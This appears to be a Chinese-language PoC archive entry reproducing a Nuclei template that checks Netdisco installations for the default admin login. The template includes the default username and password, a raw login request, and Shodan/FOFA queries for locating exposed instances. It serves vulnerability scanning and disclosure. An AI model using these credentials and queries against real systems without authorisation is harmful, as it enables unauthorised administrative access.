---
title: 'netdisco-default-login: Netdisco Admin - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Netdisco Admin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/netdisco/netdisco-default-login.yaml
biupoc_url: https://poc.biu.life/ti/v6-b0HKLGka0Y_tLo25AT5ql5TomRgFNqQedy8rtfu6FdN2GiXT-izlE_tQLcs5YRPMEIi212HolNG6KoLfd5q7J
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/netdisco/netdisco-default-login.yaml
- https://s4e.io/tools/netdisco-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://sourceforge.net/p/netdisco/netdisco2/88/
- https://github.com/irasnyd/netdisco/blob/master/README.md
- https://metacpan.org/release/OLIVER/App-Netdisco-2.027003/view/lib/App/Netdisco/Manual/Configuration.pod
- https://netdisco-users.narkive.com/ruZdMM2d/netdisco-admin-user-pass
- https://lucidum.io/docs/netdisco/
- https://wokka.org/netdisco/netdisco1.htm
- https://github.com/netdisco/netdisco/issues/689
---

# netdisco-default-login: Netdisco Admin - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v6-b0HKLGka0Y_tLo25AT5ql5TomRgFNqQedy8rtfu6FdN2GiXT-izlE_tQLcs5YRPMEIi212HolNG6KoLfd5q7J) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netdisco Admin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detects use of hard-coded credentials in Netdisco.

## PoC

```yaml
id: netdisco-default-login

info:
  name: Netdisco Admin - Default Login
  author: ritikchaddha
  severity: critical
  description: |
    Detects use of hard-coded credentials in Netdisco.
  impact: |
    Attackers can potentially exploit this vulnerability to gain unauthorized access to sensitive information.
  remediation: |
    Update the application to remove hard-coded credentials and implement secure credential management practices.
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Netdisco"
    fofa-query: title="Netdisco"
  tags: netdisco,default-login,vuln

variables:
  username: "netdisco"
  password: "netdisco"

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&return_url=%2Finventory

    host-redirects: true
    max-redirects: 2
    matchers:
      - type: dsl
        dsl:
          - contains_all(body, "User Management", "/admin/discoverall", "Logged in as")
          - status_code == 200
        condition: and
# digest: 4b0a00483046022100b64a904afd89d397c2e5097fb5badb8baacf657be43d4af387811067089a207d0221009b58975906d01d2c92e652d3f3cc61d7ade0cbc704c22e0d1f6fc2c0304dfc07:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netdisco-default-login-netdisco-admin-default-login.yaml`](../../pocs/2025/2025_netdisco-default-login-netdisco-admin-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/netdisco/netdisco-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/netdisco/netdisco-default-login.yaml
- https://s4e.io/tools/netdisco-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://sourceforge.net/p/netdisco/netdisco2/88/
- https://github.com/irasnyd/netdisco/blob/master/README.md
- https://metacpan.org/release/OLIVER/App-Netdisco-2.027003/view/lib/App/Netdisco/Manual/Configuration.pod
- https://netdisco-users.narkive.com/ruZdMM2d/netdisco-admin-user-pass
- https://lucidum.io/docs/netdisco/
- https://wokka.org/netdisco/netdisco1.htm
- https://github.com/netdisco/netdisco/issues/689
